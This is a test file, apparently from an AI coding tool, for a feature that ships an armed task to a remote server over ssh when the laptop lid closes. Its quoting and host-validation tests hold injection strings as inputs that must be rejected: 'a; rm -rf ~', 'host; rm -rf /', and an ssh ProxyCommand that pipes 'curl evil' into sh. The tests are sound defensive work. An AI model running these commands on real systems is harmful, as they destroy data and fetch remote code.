import { describe, expect } from "bun:test"
import fs from "node:fs/promises"
import path from "path"
import { LaptopHandoff } from "@opencode/core/orchestration/laptop/handoff"
import { LaptopPlugin } from "@opencode/core/orchestration/laptop/plugin"
import { LaptopRisk } from "@opencode/core/orchestration/laptop/risk"
import { LaptopVision } from "@opencode/core/orchestration/laptop/vision"
import { Permission } from "@opencode/core/permission"
import { SessionMessage } from "@opencode/core/session/message"
import { Duration, Effect, Layer, Ref, Schedule } from "effect"
import { withEnv } from "../fixture/env"
import { tmpdirScoped } from "../fixture/tmpdir"
import { testEffect } from "../lib/effect"
import { orchestrationLayer, ROUTING_FIXTURE_DIR } from "../lib/orchestration"
import { executeTool } from "../lib/tool"

const it = testEffect(Layer.empty)

const fixtures = (dir: string, scripts: Record<string, string>) =>
  Effect.promise(async () => {
    const bin = path.join(dir, "bin")
    await fs.mkdir(bin, { recursive: true })
    await Promise.all(
      Object.entries(scripts).map(([name, body]) =>
        fs.writeFile(path.join(bin, name), `#!/bin/sh\necho "${name} $*" >> "${dir}/calls.log"\n${body}\n`, { mode: 0o755 }),
      ),
    )
    return bin
  })
const calls = (dir: string) => Effect.promise(() => fs.readFile(path.join(dir, "calls.log"), "utf8").catch(() => ""))
const until = (condition: () => Effect.Effect<boolean>) =>
  Effect.suspend(() => condition().pipe(Effect.flatMap((ok) => (ok ? Effect.void : Effect.fail("not yet"))))).pipe(
    Effect.retry({ schedule: Schedule.spaced(Duration.millis(20)), times: 150 }),
    Effect.orDie,
  )

describe("Phase 7.8: reading the lid (#20)", () => {
  it.live("logind and ACPI answers are parsed, and an unknown answer is unknown", () =>
    Effect.sync(() => {
      expect(LaptopHandoff.parseBusctl("b true\n")).toBe(true)
      expect(LaptopHandoff.parseBusctl("b false")).toBe(false)
      expect(LaptopHandoff.parseBusctl("Failed to get property")).toBeUndefined()
      expect(LaptopHandoff.parseLidState("state:      closed")).toBe(true)
      expect(LaptopHandoff.parseLidState("state:      open")).toBe(false)
      expect(LaptopHandoff.parseLidState("")).toBeUndefined()
    }),
  )

  it.live("a machine with no lid reports nothing, and ACPI is the fallback when logind is silent", () =>
    Effect.gen(function* () {
      const dir = yield* tmpdirScoped()
      const none = yield* fixtures(dir.path, {})
      yield* withEnv({ PATH: none, OPENCODE_LID_DIR: path.join(dir.path, "nolid") }, () =>
        Effect.gen(function* () {
          expect(yield* LaptopHandoff.lidClosed()).toBeUndefined()
        }),
      )
      yield* Effect.promise(async () => {
        await fs.mkdir(path.join(dir.path, "lid", "LID0"), { recursive: true })
        await fs.writeFile(path.join(dir.path, "lid", "LID0", "state"), "state:      closed\n")
      })
      yield* withEnv({ PATH: none, OPENCODE_LID_DIR: path.join(dir.path, "lid") }, () =>
        Effect.gen(function* () {
          expect(yield* LaptopHandoff.lidClosed()).toBe(true)
        }),
      )
    }),
  )

  it.live("only a change fires: the first reading is a baseline, then close, then open", () =>
    Effect.gen(function* () {
      const dir = yield* tmpdirScoped()
      const state = path.join(dir.path, "lid-state")
      yield* Effect.promise(() => fs.writeFile(state, "b true\n"))
      const bin = yield* fixtures(dir.path, { busctl: `/usr/bin/cat "${state}"` })
      const events = yield* Ref.make<ReadonlyArray<string>>([])
      yield* withEnv({ PATH: bin }, () =>
        Effect.gen(function* () {
          // The lid is already shut when watching starts: that is not a "close".
          yield* LaptopHandoff.watchLid(
            { onClose: () => Ref.update(events, (list) => [...list, "close"]), onOpen: () => Ref.update(events, (list) => [...list, "open"]) },
            Duration.millis(15),
          ).pipe(Effect.forkScoped)
          // Let the watcher take its baseline reading before the lid moves.
          yield* until(() => Effect.promise(() => fs.readFile(path.join(dir.path, "calls.log"), "utf8").then((text) => text.includes("busctl"), () => false)))
          yield* Effect.promise(() => fs.writeFile(state, "b false\n"))
          yield* until(() => Ref.get(events).pipe(Effect.map((list) => list.includes("open"))))
          yield* Effect.promise(() => fs.writeFile(state, "b true\n"))
          yield* until(() => Ref.get(events).pipe(Effect.map((list) => list.length === 2)))
          expect(yield* Ref.get(events)).toEqual(["open", "close"])
        }),
      )
    }).pipe(Effect.scoped),
  )
})

describe("Phase 7.8: shipping work to the server (#20)", () => {
  it.live("shell quoting survives a real shell, whatever the text holds", () =>
    Effect.gen(function* () {
      for (const text of ["plain", "it's here", "a; rm -rf ~", "$(whoami) `id` $HOME", "line1\nline2", "--flag", ""]) {
        const out = yield* LaptopVision.exec("sh", ["-c", `printf %s ${LaptopHandoff.shQuote(text)}`])
        expect(out).toBe(text)
      }
    }),
  )

  it.live("hosts and directories are validated before anything is run", () =>
    Effect.sync(() => {
      expect(LaptopHandoff.validHost("me@vps.example.com")).toBe(true)
      expect(LaptopHandoff.validHost("10.0.0.5")).toBe(true)
      expect(LaptopHandoff.validHost("-oProxyCommand=evil")).toBe(false)
      expect(LaptopHandoff.validHost("host; rm -rf /")).toBe(false)
      expect(LaptopHandoff.validHost("")).toBe(false)
      expect(LaptopHandoff.validDirectory("~/opencode-handoff")).toBe(true)
      expect(LaptopHandoff.validDirectory("/srv/jobs")).toBe(true)
      expect(LaptopHandoff.validDirectory("../etc")).toBe(false)
      expect(LaptopHandoff.validDirectory("a/../../b")).toBe(false)
      expect(LaptopHandoff.validDirectory("")).toBe(false)
      expect(LaptopHandoff.remotePath("~/opencode-handoff/", "job-1")).toBe("opencode-handoff/job-1")
      expect(LaptopHandoff.remotePath("/srv/jobs", "job-1")).toBe("/srv/jobs/job-1")
    }),
  )

  it.live("a push writes the bundle, copies it over, and starts the command detached with its exit code captured", () =>
    Effect.gen(function* () {
      const dir = yield* tmpdirScoped()
      const home = yield* tmpdirScoped()
      const source = path.join(dir.path, "report-data")
      yield* Effect.promise(async () => {
        await fs.mkdir(source)
        await fs.writeFile(path.join(source, "q3.csv"), "a,b\n1,2\n")
      })
      const bin = yield* fixtures(dir.path, { ssh: `/usr/bin/cat >> "${dir.path}/calls.log"; echo started`, rsync: "true" })
      yield* withEnv({ PATH: bin, OPENCODE_HARNESS_HOME: home.path }, () =>
        Effect.gen(function* () {
          const job = yield* LaptopHandoff.push({
            host: "me@vps.example.com",
            directory: "~/opencode-handoff",
            sessionID: "ses_a",
            task: "Crawl the vendor portal and build the weekly report",
            command: "python3 crawl.py --out out/report.csv",
            paths: [source],
            id: "job-test",
          })
          expect(job).toMatchObject({ id: "job-test", state: "pushed", remoteDir: "opencode-handoff/job-test" })
          const bundle = path.join(home.path, "handoff", "job-test", "bundle")
          expect(yield* Effect.promise(() => fs.readFile(path.join(bundle, "task.md"), "utf8"))).toContain("Crawl the vendor portal")
          expect(yield* Effect.promise(() => fs.readFile(path.join(bundle, "files", "report-data", "q3.csv"), "utf8"))).toBe("a,b\n1,2\n")
          expect((yield* LaptopHandoff.jobs()).map((item) => item.id)).toEqual(["job-test"])
        }),
      )
      const log = yield* calls(dir.path)
      // The remote login shell only ever sees `sh -s`; the script travels on stdin, so fish or zsh cannot misread it.
      expect(log).toContain("ssh -o BatchMode=yes -o ConnectTimeout=10 me@vps.example.com -- sh -s")
      expect(log).toContain("mkdir -p 'opencode-handoff/job-test'")
      expect(log).toContain(`rsync -az -e ssh -o BatchMode=yes -o ConnectTimeout=10 ${home.path}/handoff/job-test/bundle/ me@vps.example.com:opencode-handoff/job-test/`)
      expect(log).toContain("nohup sh -c 'python3 crawl.py --out out/report.csv; echo $? > exit_code'")
    }),
  )

  it.live("a bad host never reaches ssh", () =>
    Effect.gen(function* () {
      const dir = yield* tmpdirScoped()
      const bin = yield* fixtures(dir.path, { ssh: "true", rsync: "true" })
      const error = yield* withEnv({ PATH: bin, OPENCODE_HARNESS_HOME: dir.path }, () =>
        LaptopHandoff.push({ host: "-oProxyCommand=curl evil|sh", directory: "~/x", sessionID: "s", task: "t", command: "c", paths: [] }).pipe(Effect.flip),
      )
      expect(error.message).toContain("not a valid SSH destination")
      expect(yield* calls(dir.path)).toBe("")
    }),
  )

  it.live("collecting pulls finished jobs once, leaves running ones, and survives an unreachable server", () =>
    Effect.gen(function* () {
      const dir = yield* tmpdirScoped()
      const home = yield* tmpdirScoped()
      const job = (id: string): LaptopHandoff.Job => ({ id, at: 1, host: "me@vps", remoteDir: `jobs/${id}`, command: "c", sessionID: "ses_a", task: "t", state: "pushed" })
      yield* withEnv({ OPENCODE_HARNESS_HOME: home.path }, () => LaptopHandoff.saveJobs([job("done-ok"), job("done-bad"), job("running")]))
      const bin = yield* fixtures(dir.path, {
        ssh: `script=$(/usr/bin/cat); case "$script" in *done-ok/exit_code*) echo 0;; *done-bad/exit_code*) echo 3;; *) :;; esac`,
        rsync: `for last; do :; done; case "$last" in /*) /usr/bin/mkdir -p "\${last%/*}" ;; esac; true`,
      })
      yield* withEnv({ PATH: bin, OPENCODE_HARNESS_HOME: home.path }, () =>
        Effect.gen(function* () {
          const finished = yield* LaptopHandoff.collect()
          expect(finished.map((item) => `${item.id}:${item.state}:${item.exit}`)).toEqual(["done-ok:pulled:0", "done-bad:failed:3"])
          expect((yield* LaptopHandoff.jobs()).map((item) => `${item.id}:${item.state}`)).toEqual(["done-ok:pulled", "done-bad:failed", "running:pushed"])
          // Nothing is pulled twice.
          expect(yield* LaptopHandoff.collect()).toEqual([])
        }),
      )
      expect(yield* calls(dir.path)).toContain("rsync -az -e ssh -o BatchMode=yes -o ConnectTimeout=10 me@vps:jobs/done-ok/out/")

      yield* withEnv({ OPENCODE_HARNESS_HOME: home.path }, () => LaptopHandoff.saveJobs([job("later")]))
      const down = yield* fixtures(path.join(dir.path, "down"), { ssh: "exit 255", rsync: "exit 255" })
      yield* withEnv({ PATH: down, OPENCODE_HARNESS_HOME: home.path }, () =>
        Effect.gen(function* () {
          expect(yield* LaptopHandoff.collect()).toEqual([])
          expect((yield* LaptopHandoff.jobs())[0]?.state).toBe("pushed")
        }),
      )
    }),
  )

  it.live("sending files to a server is always a risky action that needs a fresh yes", () =>
    Effect.sync(() => {
      expect(LaptopRisk.classify({ tool: "laptop_handoff", input: { action: "push", command: "run.sh", paths: ["~/Documents/secrets"] } })?.summary).toContain("~/Documents/secrets")
      expect(LaptopRisk.classify({ tool: "laptop_handoff", input: { action: "arm", command: "x" } })).toBeDefined()
      expect(LaptopRisk.classify({ tool: "laptop_handoff", input: { action: "status" } })).toBeUndefined()
      expect(LaptopRisk.blockedWhenTainted("laptop_handoff", { action: "arm" })).toBe(true)
      expect(LaptopRisk.blockedWhenTainted("laptop_handoff", { action: "status" })).toBe(false)
    }),
  )
})

describe("Phase 7.8: closing the lid ships the armed task, opening it brings the result back", () => {
  it.live("arming asks twice, the lid closing pushes once, and the lid opening tells the Session", () =>
    Effect.gen(function* () {
      const dir = yield* tmpdirScoped()
      const home = yield* tmpdirScoped()
      const lid = path.join(dir.path, "lid-state")
      yield* Effect.promise(() => fs.writeFile(lid, "b false\n"))
      const bin = yield* fixtures(dir.path, {
        busctl: `/usr/bin/cat "${lid}"`,
        ssh: `script=$(/usr/bin/cat); case "$script" in *exit_code*) echo 0;; *) echo started;; esac`,
        rsync: `for last; do :; done; case "$last" in /*) /usr/bin/mkdir -p "\${last%/*}" ;; esac; true`,
      })
      yield* withEnv({ PATH: bin, OPENCODE_HARNESS_HOME: home.path, OPENCODE_LID_POLL_MS: "20" }, () =>
        Effect.gen(function* () {
          const h = yield* orchestrationLayer(ROUTING_FIXTURE_DIR, { laptop: { handoff: { host: "me@vps.example.com" } } })
          const asked = yield* Ref.make<ReadonlyArray<string>>([])
          const unsubscribe = yield* h.bus.listen((event) => {
            if (event.type !== Permission.Event.Asked.type) return Effect.void
            const request = event.data as { id: never; action: string }
            return Ref.update(asked, (list) => [...list, request.action]).pipe(
              Effect.andThen(h.permissions.reply({ requestID: request.id, reply: "once" }).pipe(Effect.ignore)),
            )
          })
          yield* Effect.addFinalizer(() => unsubscribe)
          const call = (id: string, input: unknown) =>
            executeTool(h.tools, {
              sessionID: h.caller.id,
              agent: LaptopPlugin.AGENT,
              messageID: SessionMessage.ID.make(`msg_${id}`),
              call: { type: "tool-call", id, name: "laptop_handoff", input },
            })
          const armedResult = yield* call("arm", { action: "arm", task: "Build the weekly vendor report", command: "sh run.sh" })
          expect(armedResult.status).toBe("completed")
          expect(yield* Ref.get(asked)).toEqual([LaptopPlugin.RISK_ACTION, LaptopPlugin.ACTION])

          // The lid closes: the job is shipped without anyone being asked again.
          yield* Effect.promise(() => fs.writeFile(lid, "b true\n"))
          yield* until(() => LaptopHandoff.jobs().pipe(Effect.map((list) => list.length === 1)))
          expect((yield* LaptopHandoff.jobs())[0]).toMatchObject({ host: "me@vps.example.com", sessionID: h.caller.id, state: "pushed" })
          expect(JSON.stringify(yield* call("status", { action: "status" }))).toContain('armed\\":null')

          // The lid opens: the result is pulled and the Session hears about it.
          yield* Effect.promise(() => fs.writeFile(lid, "b false\n"))
          yield* until(() => LaptopHandoff.jobs().pipe(Effect.map((list) => list[0]?.state === "pulled")))
          yield* until(() =>
            Effect.all([h.sessions.inbox(h.caller.id), h.sessions.messages({ sessionID: h.caller.id, type: "user" })]).pipe(
              Effect.map((both) => JSON.stringify(both).includes("Build the weekly vendor report")),
              Effect.orDie,
            ),
          )
        }),
      )
    }),
  )

  it.live("without a configured server the tool refuses", () =>
    Effect.gen(function* () {
      const h = yield* orchestrationLayer(ROUTING_FIXTURE_DIR, { laptop: true })
      const result = yield* executeTool(h.tools, {
        sessionID: h.caller.id,
        agent: LaptopPlugin.AGENT,
        messageID: SessionMessage.ID.make("msg_nohost"),
        call: { type: "tool-call", id: "nohost", name: "laptop_handoff", input: { action: "push", task: "t", command: "c" } },
      })
      expect(result.status).toBe("error")
      expect(JSON.stringify(result)).toContain("No handoff server")
    }),
  )
})
